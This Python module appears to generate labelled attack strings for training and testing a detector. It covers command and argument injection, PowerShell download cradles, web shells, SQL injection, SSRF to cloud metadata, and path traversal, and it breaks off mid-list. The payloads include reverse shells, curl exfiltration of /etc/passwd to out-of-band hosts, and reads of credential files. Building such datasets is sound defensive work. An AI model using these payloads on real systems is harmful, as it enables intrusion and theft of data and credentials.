"""Combinatorial attack generators in the shapes real exploits (nuclei, scanners, bug reports) use.

The curated ATTACK_TEMPLATES give one string per idea; real attacks vary the prefix value, the
separator, the command, the target file, the encoding and the out-of-band host. Each family is a
list of patterns (functions of a Random); patterns, not values, are split between train/val/test.
"""

from __future__ import annotations

import base64
import random
import string
import urllib.parse
from typing import Callable

Pattern = Callable[[random.Random], str]

_ALNUM = string.ascii_lowercase + string.digits


def _tok(r: random.Random, n: int = 8) -> str:
    return "".join(r.choice(_ALNUM) for _ in range(n))


def _oast(r: random.Random) -> str:
    return f"{_tok(r, r.randint(8, 20))}.{r.choice(['oast.example', 'oast.fun', 'interact.sh', 'interactsh.com', 'oastify.com', 'burpcollaborator.net', 'dnslog.cn', 'requestbin.net'])}"


def _ip(r: random.Random) -> str:
    return r.choice(["8.8.8.8", "127.0.0.1", "1.1.1.1", f"203.0.113.{r.randint(1, 254)}", f"10.{r.randint(0, 255)}.{r.randint(0, 255)}.{r.randint(1, 254)}"])


def _prefix_value(r: random.Random) -> str:
    return r.choice(["", "1", "test", "x", "a", _ip(r), "admin", "en", f"{_tok(r, 5)}.jpg", "flamegraph", "localhost", str(r.randint(1, 9999))])


_UNIX_CMDS = [
    lambda r: "id", lambda r: "whoami", lambda r: "uname -a", lambda r: "cat /etc/passwd", lambda r: "cat${IFS}/etc/passwd",
    lambda r: f"sleep {r.randint(3, 12)}", lambda r: f"ping -c {r.randint(1, 10)} {_oast(r)}", lambda r: f"nslookup {_oast(r)}",
    lambda r: f"curl {_oast(r)}", lambda r: f"wget http://{_oast(r)}/{_tok(r, 4)}", lambda r: f"echo {_tok(r)}",
    lambda r: f"ls>/tmp/{_tok(r)}.txt", lambda r: "busybox wget", lambda r: f"nc {_ip(r)} {r.randint(1024, 65535)} -e /bin/sh",
    lambda r: f"expr {r.randint(100, 999)} + {r.randint(100, 999)}", lambda r: "set /a 1337*1337", lambda r: "ifconfig",
    lambda r: f"dig {_oast(r)}", lambda r: f"curl -d @/etc/passwd {_oast(r)}", lambda r: "type C:\\Windows\\win.ini",
]


def _cmd(r: random.Random) -> str:
    return r.choice(_UNIX_CMDS)(r)


CMD_INJECTION: list[Pattern] = [
    lambda r: f"{_prefix_value(r)}{r.choice([';', '|', '||', '&', '&&', chr(10), '%0a', '%3b', '%7c', '%26'])}{_cmd(r)}{r.choice(['', ';', '#', ';#', '&', ' #', ';false', '|'])}",
    lambda r: f"{_prefix_value(r)}`{_cmd(r)}`",
    lambda r: f"`{r.choice(['id', 'whoami', 'uname -a', 'pwd', 'cat /etc/passwd'])}`",
    lambda r: f"$({r.choice(['id', 'whoami', 'uname -a', 'cat /etc/passwd', 'sleep ' + str(r.randint(3, 9))])})",
    lambda r: f"&{r.choice(['echo ' + _tok(r), 'whoami', 'id', 'ping -c 1 ' + _oast(r)])}",
    lambda r: f"{_prefix_value(r)}$({_cmd(r)})",
    lambda r: f"{_prefix_value(r)}{r.choice([';', '|', '&&'])}{_cmd(r)}{r.choice([';', '|', '&&'])}{_cmd(r)}",
    lambda r: f"{_prefix_value(r)}'{r.choice([';', '|', '&&'])}{_cmd(r)}{r.choice([';', '#', ''])}'",
    lambda r: f"{_prefix_value(r)}\"{r.choice([';', '|'])}{_cmd(r)}{r.choice([';#', '#', ''])}",
    lambda r: f"{_prefix_value(r)}{r.choice([';', '|'])}{_cmd(r).replace(' ', r.choice(['${IFS}', '$IFS$9', '%09', '+']))}",
    lambda r: f"{_prefix_value(r)}%0a{_cmd(r)}%0a",
    lambda r: f"{_prefix_value(r)}; python3 -c \"import subprocess;print(subprocess.check_output(['id']))\"",
    lambda r: f"{_prefix_value(r)}| perl -e 'system(\"id\")'",
    lambda r: f"$(printf '\\x69\\x64')",
    lambda r: f"$(printf '\\x77\\x68\\x6f\\x61\\x6d\\x69')",
    lambda r: f"{r.choice(['', '1', 'x'])};{r.choice(['id', 'whoami', 'uname'])}",
    lambda r: f"{r.choice(['', '1', 'a'])}|{r.choice(['id', 'whoami', 'uname -a'])}",
    lambda r: f"$({r.choice(['id', 'whoami', 'pwd'])})",
    lambda r: f"`{r.choice(['id', 'whoami', 'pwd'])}`",
    lambda r: f";/bin/sh -c {r.choice(['id', 'whoami', 'uname'])}",
    lambda r: f"%0a{r.choice(['id', 'whoami', 'uname -a'])}",
    lambda r: f"%3bcat /etc/passwd",
    lambda r: f"&&{r.choice(['uname -a', 'id', 'whoami'])}",
    lambda r: f"&net user",
    lambda r: f"( ) {{ :; }}; /bin/{r.choice(['sh', 'bash'])} -c '{r.choice(['id', 'whoami', 'uname -a'])}'",
    lambda r: f"() {{ _; }} >_[$($())] {{ /bin/{r.choice(['id', 'whoami', 'echo ok'])}; }}",
    lambda r: f"() {{ (a)=>\\' sh -c \"{r.choice(['whoami', 'id'])}\"",
    lambda r: f"-d allow_url_include=1 -d auto_prepend_file=php://input",
    lambda r: f"{_prefix_value(r)};{{cat,/etc/passwd}}",
    lambda r: f"{_prefix_value(r)};$'\x69\x64'",
    lambda r: f"{_prefix_value(r)};/???/??t /???/p??s??",
    lambda r: f"{_prefix_value(r)}\t|\t{r.choice(['id', 'whoami', 'uname -a'])}",
    lambda r: f"{_prefix_value(r)};base64 -d<<<{base64.b64encode(b'id').decode()}|sh",
]

# CLI argument / flag injection (git, tar, curl, wget, sendmail, ffmpeg, ImageMagick, etc.)
ARG_INJECTION: list[Pattern] = [
    lambda r: f"--output={r.choice(['/tmp/', '/var/www/html/', '/dev/shm/'])}{_tok(r, 6)}.{r.choice(['php', 'sh', 'txt', 'jsp'])}",
    lambda r: f"-o {r.choice(['/tmp/', '/var/www/html/', '/etc/cron.d/'])}{_tok(r, 6)}",
    lambda r: f"--upload-pack={r.choice(['sh -c id', 'touch /tmp/' + _tok(r, 5), 'curl ' + _oast(r)])}",
    lambda r: f"--upload-file={r.choice(['/etc/passwd', '/etc/hosts', '/proc/self/environ'])}",
    lambda r: f"target=--upload-file={r.choice(['/etc/passwd', '/etc/hosts'])}",
    lambda r: f"-o ProxyCommand=/bin/sh -c {r.choice(['id', 'whoami', 'curl ' + _oast(r)])}",
    lambda r: f"arg=-o ProxyCommand=/bin/sh -c id",
    lambda r: f"--checkpoint-action=exec={r.choice(['sh', '/bin/sh -c id', 'curl ' + _oast(r)])}",
    lambda r: f"--eval={r.choice(['system(\"id\")', 'import os;os.system(\"id\")', 'require(\"child_process\").exec(\"id\")'])}",
    lambda r: f"--config={r.choice(['/etc/passwd', '/tmp/' + _tok(r, 5) + '.conf', 'http://' + _oast(r) + '/c.yml'])}",
    lambda r: f"-{r.choice(['T', 'f', 'd', 'F'])} {r.choice(['@/etc/passwd', '/etc/passwd', '/proc/self/environ'])}",
    lambda r: f"--proxy=http://{_oast(r)}:{r.choice([80, 8080, 3128])}",
]


def _rcase(r: random.Random, word: str) -> str:
    return "".join(c.upper() if r.random() < 0.5 else c.lower() for c in word)


def _ps_b64(r: random.Random) -> str:
    # PowerShell -enc takes UTF-16LE base64: every second byte zero, so it starts like "SQBFAFgA"
    cmd = r.choice(["IEX (New-Object Net.WebClient).DownloadString('http://x/a')", "whoami", "Start-Process calc", "iwr http://x/p|iex"])
    return base64.b64encode(cmd.encode("utf-16-le")).decode()


_WIN_CMDS = [
    lambda r: "whoami", lambda r: "ipconfig /all", lambda r: "type C:\\Windows\\win.ini", lambda r: "net user",
    lambda r: f"certutil -urlcache -split -f http://{_oast(r)}/{_tok(r, 4)}.exe {_tok(r, 4)}.exe",
    lambda r: f"bitsadmin /transfer {_tok(r, 4)} http://{_oast(r)}/x.exe C:\\Users\\Public\\x.exe",
    lambda r: f"mshta http://{_oast(r)}/{_tok(r, 4)}.hta", lambda r: f"nslookup {_oast(r)}",
    lambda r: f"rundll32.exe \\\\{_oast(r)}\\share\\{_tok(r, 4)}.dll,Main",
    lambda r: f"wmic process call create \"{r.choice(['calc.exe', 'cmd /c whoami'])}\"",
]


def _ps_launcher(r: random.Random) -> str:
    sep = r.choice([" ", "\t", "%20", "+"])
    flags = r.sample(["-nop", "-noni", "-w hidden", "-ep bypass", "-sta", "-noprofile"], r.randint(0, 4))
    exe = r.choice(["powershell", "powershell.exe", "pwsh", "PowerShell.exe"])
    tail = r.choice([f"-{r.choice(['e', 'enc', 'encodedcommand', 'ec'])} {_ps_b64(r)}",
                     f"-c \"IEX(New-Object Net.WebClient).DownloadString('http://{_oast(r)}/{_tok(r, 3)}')\"",
                     f"-command \"iwr http://{_oast(r)}/{_tok(r, 3)} -useb | iex\""])
    parts = [_rcase(r, exe)] + [_rcase(r, f) for f in flags] + [tail.replace(" ", sep)]
    return sep.join(parts)


WINDOWS_CMD: list[Pattern] = [
    lambda r: _ps_launcher(r),
    lambda r: f"{_prefix_value(r)}{r.choice(['&', '|', '&&', '||', '%26', '%7c'])}{_ps_launcher(r)}",
    lambda r: f"{_prefix_value(r)}{r.choice(['&', '|', '&&', '%26'])}{_rcase(r, r.choice(['cmd', 'cmd.exe']))} /c {r.choice(_WIN_CMDS)(r)}",
    lambda r: f"{_prefix_value(r)}{r.choice(['&', '|', '&&', '%26'])}{_rcase(r, r.choice(['cmd', 'cmd.exe']))} /V:ON /c \"{r.choice(_WIN_CMDS)(r)}\"",
    lambda r: f"{_prefix_value(r)}{r.choice(['&', '|', '&&', '%26', chr(10)])}{r.choice(_WIN_CMDS)(r)}",
    lambda r: f"{_rcase(r, 'cmd.exe')} /c \"{r.choice(_WIN_CMDS)(r)}\"",
    lambda r: f"IEX(New-Object {r.choice(['Net.WebClient', 'System.Net.WebClient'])}).{r.choice(['DownloadString', 'DownloadFile'])}('http://{_oast(r)}/{_tok(r, 4)}')",
]

# Server-page code: ASP.NET / JSP / PHP directives and scriptlets written into a value
SERVER_PAGE: list[Pattern] = [
    lambda r: f'<%@ Register TagPrefix="{_tok(r, 5)}" Namespace="{r.choice(["System.Web.UI.WebControls", "Microsoft.SharePoint.WebControls", "System.Diagnostics"])}" Assembly="{r.choice(["System.Web", "Microsoft.SharePoint"])}" %>',
    lambda r: f'<%@ Page Language="{r.choice(["C#", "VB", "Jscript"])}" %><% {r.choice(["System.Diagnostics.Process.Start(" + chr(34) + "cmd.exe" + chr(34) + "," + chr(34) + "/c whoami" + chr(34) + ")", "Response.Write(Environment.MachineName)", "Response.Write(System.IO.File.ReadAllText(" + chr(34) + "c:/windows/win.ini" + chr(34) + "))"])}; %>',
    lambda r: f'<%@ Import Namespace="{r.choice(["System.Diagnostics", "System.IO", "System.Reflection"])}" %>',
    lambda r: f'<%@ page import="{r.choice(["java.io.*", "java.util.*,java.io.*", "java.lang.Runtime"])}" %><% Runtime.getRuntime().exec(request.getParameter("{_tok(r, 3)}")); %>',
    lambda r: f'<jsp:scriptlet>{r.choice(["out.println(" + chr(34) + _tok(r, 6) + chr(34) + ");", "Runtime.getRuntime().exec(" + chr(34) + "id" + chr(34) + ");"])}</jsp:scriptlet>',
    lambda r: f"<?php {r.choice(['system', 'passthru', 'shell_exec', 'exec'])}($_{r.choice(['GET', 'POST', 'REQUEST'])}['{_tok(r, 2)}']); ?>",
    lambda r: f"<?={r.choice(['`$_GET[0]`', 'phpinfo()', 'md5(' + chr(39) + _tok(r) + chr(39) + ')'])}?>",
    lambda r: f'<asp:{r.choice(["ObjectDataSource", "XmlDataSource", "SqlDataSource"])} runat="server" {r.choice(["TypeName", "DataFile", "SelectCommand"])}="{r.choice(["System.Diagnostics.Process", "http://" + _oast(r) + "/x.xml", "xp_cmdshell " + chr(39) + "whoami" + chr(39)])}" />',
    lambda r: f'@using System.Diagnostics; @{{ Process.Start("{r.choice(["cmd.exe", "powershell.exe"])}","{r.choice(["/c whoami", "/c id", "-c calc"])}"); }}',
    lambda r: f"<?php eval(base64_decode('{_b64(r, r.randint(12, 24))}')); ?>",
    lambda r: f"<?php assert($_{r.choice(['GET', 'POST', 'REQUEST'])}['{_tok(r, 3)}']); ?>",
    lambda r: f'<#assign ex="freemarker.template.utility.Execute"?new()>${{ex("{r.choice(["id", "whoami", "uname -a"])}")}}',
    lambda r: f'#set($x="")#set($rt=$x.class.forName("java.lang.Runtime"))$rt.getRuntime().exec("{r.choice(["id", "whoami"])}")',
    lambda r: f"__${{T(java.lang.Runtime).getRuntime().exec('{r.choice(['id', 'whoami'])}')}}__::.x",
    lambda r: f'<%= Request.Form["{_tok(r,3)}"]; Response.Write(CreateObject("WScript.Shell").Exec("cmd /c whoami").StdOut.ReadAll()) %>',
    lambda r: f'<%@ Register TagPrefix="{_tok(r, 4)}" Namespace="Microsoft.{r.choice(["PerformancePoint.Scorecards", "SharePoint.WebControls", "Office.Server"])}" %>',
    lambda r: f'System.Runtime.Serialization.Formatters.Binary.{r.choice(["BinaryFormatter", "SoapFormatter"])}.Deserialize({r.choice(["stream", "ms", "input"])})',
    lambda r: f'System.Web.UI.{r.choice(["LosFormatter", "ObjectStateFormatter"])}.Deserialize({r.choice(["__VIEWSTATE", "payload", "data"])})',
    lambda r: f'<WindowsIdentity xmlns="http://schemas.datacontract.org/2004/07/System.Security.Principal"><bootstrapContext>{_b64(r, 18)}</bootstrapContext></WindowsIdentity>',
    lambda r: f'<%=System.Diagnostics.Process.Start("{r.choice(["cmd.exe", "powershell.exe"])}","{r.choice(["/c id", "/c whoami"])}")%>',
    lambda r: f"<?php {r.choice(['system','passthru','shell_exec','popen'])}('{r.choice(['id','whoami','uname -a'])}'); ?>",
    lambda r: f"__import__('os').system('{r.choice(['id','whoami'])}')",
    lambda r: f"Kernel.system('{r.choice(['id','whoami'])}')",
]

_MD5 = lambda r: f"md5({_tok(r)})"  # noqa: E731
_SQL_PREFIX = ["", "1", "1'", "1\"", "1)", "1')", "1\")", "x'", "test'", "admin'", "-1", "1))", "')", "\")"]
_SQL_SUFFIX = ["", "--", "-- -", "#", "/*", ";--", " -- x", "%23", "%20--%20"]


def _sqlp(r: random.Random) -> str:
    return r.choice(_SQL_PREFIX)


def _sqls(r: random.Random) -> str:
    return r.choice(_SQL_SUFFIX)


SQLI: list[Pattern] = [
    lambda r: f"{_sqlp(r)} and extractvalue(1,concat({r.choice(['0x7e', '0x5c', 'char(126)'])},(select {r.choice([_MD5(r), 'user()', 'version()', 'database()'])}))){_sqls(r)}",
    lambda r: f"{_sqlp(r)} and updatexml({r.choice(['1', '0x23'])},concat(0x7e,{r.choice([_MD5(r), 'user()', '@@version'])},0x7e),1){_sqls(r)}",
    lambda r: f"{_sqlp(r)} and (select 1 from (select(sleep({r.randint(3, 12)})))a){_sqls(r)}",
    lambda r: f"{_sqlp(r)}{r.choice([' and ', ' or ', '*', '||', ' AND '])}if(now()=sysdate(),sleep({r.randint(3, 12)}),0){_sqls(r)}",
    lambda r: f"{_sqlp(r)} union {r.choice(['', 'all '])}select {','.join(r.choice(['null', '1', _MD5(r), 'user()', 'version()']) for _ in range(r.randint(1, 8)))}{_sqls(r)}",
    lambda r: f"{_sqlp(r)} and {r.randint(1, 9999)}={r.randint(1, 9999)}{_sqls(r)}",
    lambda r: f"{_sqlp(r)}; waitfor delay '0:0:{r.randint(3, 12)}'{_sqls(r)}",
    lambda r: f"{_sqlp(r)} and (select {r.randint(1000, 9999)} from pg_sleep({r.randint(3, 12)})){_sqls(r)}",
    lambda r: f"{_sqlp(r)} or {r.choice(['1=1', 'true', chr(39) + 'a' + chr(39) + '=' + chr(39) + 'a'])}{_sqls(r)}",
    lambda r: f"{_sqlp(r)} order by {r.randint(1, 30)}{_sqls(r)}",
    lambda r: f"(select*from(select(sleep({r.randint(3, 12)})))a)",
    lambda r: f"{_sqlp(r)} and benchmark({r.randint(10**6, 10**7)},md5(1)){_sqls(r)}",
    lambda r: f"{_sqlp(r)} and 1=(select 1 from dual where 1=1 and {_MD5(r)}){_sqls(r)}",
    lambda r: f"{_sqlp(r)} procedure analyse(extractvalue(rand(),concat(0x3a,version())),1){_sqls(r)}",
    lambda r: f"{_sqlp(r)} and gtid_subset(concat(0x7e,(select {_MD5(r)}),0x7e),1){_sqls(r)}",
    lambda r: f"{r.choice(['0', '1', 'admin'])}'XOR(if(now()=sysdate(),sleep({r.randint(3, 12)}),0))XOR'Z",
    lambda r: f"{_tok(r, 5)}' || '1' ; && 1<=>0 && 1-1 && 1<=>1 && 1#",
    lambda r: f"{_sqlp(r)} /*!50000UNION*/ /*!50000SELECT*/ {','.join(str(i) for i in range(1, r.randint(3, 7)))}{_sqls(r)}",
    lambda r: f"{r.randint(1, 99)} DIV 0 UNION SELECT user(),version(){_sqls(r)}",
    lambda r: f"{_sqlp(r)} and {r.choice(['username', 'name', 'id'])} RLIKE '^{r.choice(['a', 'adm', '1'])}'{_sqls(r)}",
    lambda r: f"{_sqlp(r)};SELECT DBMS_PIPE.RECEIVE_MESSAGE(CHR({r.randint(65,90)})||CHR({r.randint(65,90)}),{r.randint(3,9)}) FROM DUAL{_sqls(r)}",
    lambda r: f"{_sqlp(r)} union select pg_read_file('/etc/passwd'){_sqls(r)}",
    lambda r: f"{_sqlp(r)} and UTL_INADDR.GET_HOST_ADDRESS('{_oast(r)}') {r.choice(['IS NOT NULL', 'IS NULL', '>0', '=1'])}{_sqls(r)}",
    lambda r: f"{_sqlp(r)} and UTL_INADDR.GET_HOST_NAME('{_ip(r)}') {r.choice(['IS NOT NULL', 'LIKE chr(37)'])}{_sqls(r)}",
    lambda r: f"{_sqlp(r)} and {r.choice(['UTL_HTTP.REQUEST', 'HTTPURITYPE', 'CTXSYS.DRITHSX.SN'])}('{r.choice(['http://' + _oast(r) + '/' + _tok(r, 4), '1'])}') {r.choice(['IS NOT NULL', '=1'])}{_sqls(r)}",
    lambda r: f"{_sqlp(r)} and DBMS_LDAP.INIT('{_oast(r)}', {r.choice([389, 636, 1389])}) {r.choice(['IS NOT NULL', '>0'])}{_sqls(r)}",
    lambda r: f"{_sqlp(r)} and XMLType('<:x>'||'{_oast(r)}') {r.choice(['IS NOT NULL', '=1'])}{_sqls(r)}",
    lambda r: f"{_sqlp(r)} and pg_ls_dir('{r.choice(['/etc', '/var/lib/postgresql', '.'])}') {r.choice(['IS NOT NULL', 'LIKE chr(37)'])}{_sqls(r)}",
    lambda r: f"{_sqlp(r)} and pg_catalog.current_setting('{r.choice(['data_directory', 'hba_file', 'config_file'])}') IS NOT NULL{_sqls(r)}",
    lambda r: f"{_sqlp(r)} and dblink_connect('host={_oast(r)} dbname={_tok(r, 4)}') IS NOT NULL{_sqls(r)}",
    lambda r: f"{_sqlp(r)} and query_to_xml('SELECT {_tok(r, 4)} FROM pg_user',false,true,'') IS NOT NULL{_sqls(r)}",
    lambda r: f"{_sqlp(r)} and lo_import('{r.choice(['/etc/passwd', '/etc/hostname'])}')>0{_sqls(r)}",
    lambda r: f"{_sqlp(r)} union select OPENROWSET('SQLNCLI','Server={_oast(r)};Trusted_Connection=yes;','SELECT 1'){_sqls(r)}",
    lambda r: f"{_sqlp(r)} union select fn_xe_file_target_read_file('{r.choice(['C:\\*.xel', '/var/opt/mssql/*.xel'])}',null,null,null){_sqls(r)}",
    lambda r: f"{_sqlp(r)} union select LOAD_FILE('{r.choice(['/etc/passwd', '/etc/my.cnf', '/var/www/html/index.php'])}'){_sqls(r)}",
    lambda r: f"{_sqlp(r)}/*{_tok(r, 4)}*/{r.choice(['AND', 'OR', 'HAVING'])}/*{_tok(r, 4)}*/{r.randint(1,9)}={r.randint(1,9)}/*{_tok(r, 3)}*/",
    lambda r: f"{_sqlp(r)}/*{_tok(r, 3)}*/UNION/*{_tok(r, 3)}*/SELECT/*{_tok(r, 3)}*/NULL,{r.choice(['version()', 'user()', 'current_user'])}{_sqls(r)}",
    lambda r: f"{_sqlp(r)} union select sql from sqlite_master where type='table'{_sqls(r)}",
    lambda r: f"{_sqlp(r)} and randomblob({r.randint(10000000, 99999999)}){_sqls(r)}",
    lambda r: f"{_sqlp(r)}; exec master..xp_cmdshell '{r.choice(['whoami', 'ipconfig', 'ping ' + _oast(r)])}'{_sqls(r)}",
    lambda r: f"{_sqlp(r)} and 1=CONVERT(int,@@version){_sqls(r)}",
    lambda r: f"{_sqlp(r)} and CAST((SELECT version()) AS INT)=1{_sqls(r)}",
    lambda r: f"{_sqlp(r)}; COPY cmd_exec FROM PROGRAM '{r.choice(['id', 'whoami', 'curl ' + _oast(r)])}'{_sqls(r)}",
    lambda r: f"{r.choice([chr(39), chr(34)])} OR 1=1--",
    lambda r: f"{r.choice(['1', '0'])}' UNION SELECT NULL,NULL--",
    lambda r: f"1 AND SLEEP({r.randint(3, 10)})--",
    lambda r: f"1' AND (SELECT COUNT(*) FROM information_schema.tables)>0--",
    lambda r: f"' OR '1'='1",
    lambda r: f"admin'--",
    lambda r: f"1' UNION SELECT 1,2,3--",
    lambda r: f"' AND SLEEP({r.randint(3,10)})--",
    lambda r: f"1' AND 1=1--",
    lambda r: f"') OR ('1'='1",
    lambda r: f'1" OR "1"="1',
    lambda r: f"{r.randint(1, 999)} AND {r.randint(1000, 9999)}={r.randint(1000, 9999)}--",
    lambda r: f"{r.randint(1, 999)}/*{_tok(r, 3)}*/OR/*{_tok(r, 3)}*/true",
    lambda r: f"{r.randint(1, 999)} HAVING {r.randint(1, 9)}={r.randint(1, 9)}--",
    lambda r: f"{r.randint(1, 999)}; DROP TABLE {r.choice(['audit_logs', 'sessions', 'accounts'])}--",
    lambda r: f"{r.choice(['', 'name,', 'id,'])}(CASE WHEN ({r.randint(1,9)}={r.randint(1,9)}) THEN {r.choice(['id', 'name', '1'])} ELSE {r.choice(['price', 'date', '1/0'])} END)",
    lambda r: f"{_sqlp(r)} AND (SELECT CASE WHEN ({r.randint(1,9)}={r.randint(1,9)}) THEN 1 ELSE 1/(SELECT 0) END)=1{_sqls(r)}",
    lambda r: f"{r.choice(['', 'sort='])}IIF(1=1,{r.choice(['id','name'])},{r.choice(['price','title'])})",
    lambda r: f"{_sqlp(r)} AND ELT(1=1,pg_sleep({r.randint(1,5)}),0){_sqls(r)}",
    lambda r: f"{_sqlp(r)} AND CAST((SELECT version()) AS NUMERIC)=1{_sqls(r)}",
    lambda r: f"{_sqlp(r)} AND EXP(~(SELECT * FROM (SELECT user())x)){_sqls(r)}",
    lambda r: f"{r.randint(1,9)}={r.randint(1,9)} AND 2=LIKE('ABCDEFG',UPPER(HEX(RANDOMBLOB({r.randint(10000000,50000000)}/2))))",
]

_METADATA = [
    "169.254.169.254/latest/meta-data/", "169.254.169.254/latest/meta-data/iam/security-credentials/",
    "169.254.169.254/latest/user-data", "metadata.google.internal/computeMetadata/v1/", "169.254.169.254/metadata/instance?api-version=2021-02-01",
    "100.100.100.200/latest/meta-data/", "169.254.170.2/v2/credentials", "[fd00:ec2::254]/latest/meta-data/",
    "169.254.169.254/latest/api/token", "169.254.169.254/computeMetadata/v1/instance/service-accounts/default/token",
    "169.254.169.254/opc/v2/instance/", "169.254.169.254/metadata/v1.json", "192.0.0.192/latest/",
]
# other spellings of 169.254.169.254
_METADATA_ALT = ["2852039166", "0xa9fea9fe", "0251.0376.0251.0376", "[::ffff:a9fe:a9fe]", "169.254.169.254.nip.io", "instance-data", "metadata.google.internal", "169.254.169.254:80"]
_LOCAL_HOSTS = ["127.0.0.1", "localhost", "0.0.0.0", "127.1", "0x7f000001", "2130706433", "[::1]", "[::]", "017700000001", "127.0.0.1.nip.io", "localtest.me"]

SSRF_OOB: list[Pattern] = [
    lambda r: f"{r.choice(['http', 'https'])}://{r.choice(_METADATA)}",
    lambda r: f"{r.choice(['http', 'https', 'gopher', 'dict'])}://{r.choice(_LOCAL_HOSTS)}:{r.choice([22, 25, 6379, 8080, 9200, 2375, 11211, 3306, 5432, 80])}/{r.choice(['', '_INFO', 'admin', 'stats', '_FLUSHALL', 'v1.24/containers/json'])}",
    lambda r: f"{r.choice(['ldap', 'rmi', 'dns', 'ldaps', 'iiop', 'corba'])}://{_oast(r)}{r.choice(['', '/a', '/Exploit', ':1389/x'])}",
    lambda r: f"{r.choice(['file', 'netdoc', 'jar'])}://{r.choice(['/etc/passwd', '/c:/windows/win.ini', 'localhost/etc/hosts', '/proc/self/environ'])}",
    lambda r: f"{r.choice(['url', 'u', 'target', 'dest', 'callback', 'imageurl'])}={urllib.parse.quote('http://' + r.choice(_METADATA + _LOCAL_HOSTS), safe='')}",
    lambda r: f"{r.choice(['http', 'https', 'HTTP', 'hTTp'])}://{r.choice(_METADATA_ALT)}/{r.choice(['latest/meta-data/', 'computeMetadata/v1/', 'metadata/instance', 'latest/user-data', ''])}",
    lambda r: f'{{"{r.choice(["url", "webhook", "callback", "avatar", "feed", "endpoint"])}":"http://{r.choice(_METADATA + _METADATA_ALT)}"}}',
    lambda r: f"{r.choice(['http', 'https'])}://{_tok(r, 5)}.example@{r.choice(['169.254.169.254', '127.0.0.1', 'localhost'])}/{r.choice(['latest/meta-data/', 'admin', ''])}",
    lambda r: f"gopher://{r.choice(_LOCAL_HOSTS)}:{r.choice([6379, 25, 11211])}/_{urllib.parse.quote(r.choice(['SET x 1', 'CONFIG SET dir /tmp', 'HELO x', 'stats']))}",
]

_TRAV_TARGETS = [
    "etc/passwd", "etc/shadow", "etc/hosts", "WEB-INF/web.xml", "windows/win.ini", "appsettings.json", ".env", "wp-config.php",
    "flask_app.py", "proc/self/environ", "config/database.yml", "boot.ini", "WEB-INF/classes/application.properties",
    "conf/server.xml", ".git/config", "var/log/apache2/access.log", "root/.ssh/id_rsa", "usr/local/etc/php.ini",
]
_TRAV_UNITS = ["../", "..\\", "..%2f", "%2e%2e/", "%2e%2e%2f", "..%5c", "....//", "..;/", "%252e%252e%252f", "%c0%ae%c0%ae/", "..%c0%af", ".%2e/", "..%252f"]

PATH_TRAVERSAL: list[Pattern] = [
    lambda r: r.choice(_TRAV_UNITS) * r.randint(2, 9) + r.choice(_TRAV_TARGETS),
    lambda r: f"/{r.choice(['static', 'images', 'assets', 'api/v1', 'download', 'files', 'cgi-bin', 'resources'])}/" + r.choice(_TRAV_UNITS) * r.randint(1, 8) + r.choice(_TRAV_TARGETS),
    lambda r: f"{r.choice(['file', 'path', 'page', 'template', 'doc', 'name', 'filename', 'include'])}=" + r.choice(_TRAV_UNITS) * r.randint(2, 8) + r.choice(_TRAV_TARGETS),
    lambda r: f"/{r.choice(['api', 'app', 'portal', 'console'])}/..;/{r.choice(['manager/html', 'admin', 'actuator/env', 'jmx-console', 'host-manager/html'])}",
    lambda r: f"{r.choice(['/', 'C:/', 'file:///'])}{r.choice(_TRAV_TARGETS)}%00.{r.choice(['png', 'jpg', 'html'])}",
    lambda r: f"/{_tok(r, 6)}/../{r.choice(['WEB-INF/web.xml', '.env', 'flask_app.py', 'server.js', 'settings.py'])}",
    lambda r: f"../{r.choice(['WEB-INF/web.xml', 'META-INF/MANIFEST.MF', 'etc/passwd', 'windows/win.ini'])}",
    lambda r: f"/{r.choice(['wp-config.php.bak', 'config.yml.swp', 'docker-compose.yml', '.aws/credentials', '.env.old'])}",
    lambda r: f"php://filter/read=convert.base64-encode/resource={r.choice(['index.php', 'config.php', 'wp-config.php'])}",
    lambda r: f"file:/etc/{r.choice(['passwd', 'hosts', 'shadow'])}",
    lambda r: r.choice([
        "/usr/local/apache2/conf/httpd.conf",
        "/usr/local/etc/nginx/nginx.conf",
        "/opt/tomcat/conf/tomcat-users.xml",
        "/var/log/nginx/error.log",
        "/var/log/apache2/access.log",
        "/etc/nginx/nginx.conf",
        "../etc/nginx/nginx.conf",
        "../../usr/local/apache2/conf/httpd.conf",
        "../opt/tomcat/conf/tomcat-users.xml",
        "../../var/log/nginx/error.log",
        "../var/log/apache2/access.log",
        "//etc/passwd",
        "/./etc/shadow",
        "/root/.ssh/id_rsa",
        "/proc/self/cmdline",
        "C:/Windows/System32/drivers/etc/hosts",
        "C:/boot.ini",
        "/dev/tcp/198.51.100.9/4444",
    ]),
    lambda r: f"/{r.choice(['usr/local', 'opt', 'var/log', 'etc'])}/{_tok(r, 5)}/{r.choice(['httpd.conf', 'nginx.conf', 'php.ini', 'error.log', 'tomcat-users.xml', 'id_rsa'])}",
    lambda r: r.choice(["..%c0%af", "..%c1%9c", "..%e0%80%af", "..%e0%81%9c", "..%252f", "..%255c", ".%2e/"]) * r.randint(2, 6)
    + r.choice(["", "etc/passwd", "windows/win.ini", "boot.ini", "windows/system32/drivers/etc/hosts"]),
    lambda r: f"/{r.choice(['cgi-bin', 'icons', 'static', 'assets'])}/{r.choice(['.%2e/.%2e/.%2e', '.%%32%65/.%%32%65/.%%32%65', '..%2f..%2f..%2f', '....//....//'])}"
    f"/{r.choice(['etc/passwd', 'etc/nginx/nginx.conf', 'var/log/nginx/error.log', 'Windows/win.ini'])}",
    lambda r: f"https:{_oast(r)}/cb",
]

TEMPLATE_EL: list[Pattern] = [
    lambda r: f"{{{{{r.randint(100, 9999)}*{r.randint(100, 9999)}}}}}",
    lambda r: f"${{{r.randint(100, 9999)}*{r.randint(100, 9999)}}}",
    lambda r: f"#{{{r.randint(100, 9999)}*{r.randint(100, 9999)}}}",
    lambda r: f"<%= {r.randint(100, 9999)}*{r.randint(100, 9999)} %>",
    lambda r: f"${{T(java.lang.Runtime).getRuntime().exec('{_cmd(r)}')}}",
    lambda r: f"%{{(#a=@java.lang.Runtime@getRuntime().exec('{_cmd(r)}'))}}",
    lambda r: f"{{{{config.__class__.__init__.__globals__['os'].popen('{_cmd(r)}').read()}}}}",
    lambda r: f"{{{{''.__class__.__mro__[1].__subclasses__()}}}}",
    lambda r: f"${{''.getClass().forName('java.lang.Runtime').getMethod('exec',''.getClass()).invoke(null,'{_cmd(r)}')}}",
    lambda r: f"{{{{request|attr('application')|attr('\\x5f\\x5fglobals\\x5f\\x5f')}}}}",
